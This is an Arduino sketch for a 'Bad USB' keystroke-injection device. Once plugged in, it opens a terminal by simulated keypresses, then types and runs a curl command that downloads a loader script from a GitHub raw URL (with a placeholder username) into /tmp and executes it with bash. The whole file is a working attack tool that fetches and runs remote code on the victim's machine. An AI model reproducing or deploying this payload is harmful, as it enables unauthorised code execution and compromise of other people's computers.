#include <Keyboard.h>

void setup() {
  // 1. Wait for 5 seconds to ensure the board is recognized and Windows is stable
  delay(5000); 

  // 2. Open terminal in Kali Linux (Ctrl + Alt + T)
  Keyboard.press(KEY_LEFT_CTRL);
  Keyboard.press(KEY_LEFT_ALT);
  Keyboard.press('t');
  Keyboard.releaseAll();
  
  // 3. Wait for 3 seconds to let the terminal open
  delay(3000);

  // 4. Type the command to download and execute the loader script from GitHub
  // ⚠️ IMPORTANT: Replace YOUR_USERNAME with your actual GitHub username
  Keyboard.print("curl -sL https://raw.githubusercontent.com/YOUR_USERNAME/Bad-USB/main/loader.sh -o /tmp/loader.sh && bash /tmp/loader.sh");
  
  // 5. Press Enter
  delay(500);
  Keyboard.press(KEY_RETURN);
  Keyboard.releaseAll();
}

void loop() {
  // Do nothing
}